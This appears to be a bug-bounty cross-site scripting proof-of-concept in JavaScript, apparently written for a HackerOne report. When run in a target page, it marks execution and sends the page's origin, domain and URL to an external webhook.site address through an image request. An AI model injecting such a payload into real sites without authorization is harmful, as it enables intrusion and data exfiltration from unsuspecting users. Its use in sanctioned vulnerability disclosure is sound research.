/* Bug-bounty PoC (HackerOne: Next). Harmless proof-of-execution only. */
(function(){
  try {
    window.__NEXT_LOGIN_XSS_POC = "executed-on-" + document.domain;
    document.title = "XSS-POC-" + document.domain;
    var b = "https://webhook.site/8c2c227d-84cc-4e87-9c42-215349af5382/poc";
    var q = "?origin=" + encodeURIComponent(location.origin) +
            "&domain=" + encodeURIComponent(document.domain) +
            "&href=" + encodeURIComponent(location.href.substring(0,300));
    new Image().src = b + q;
  } catch(e) {}
})();
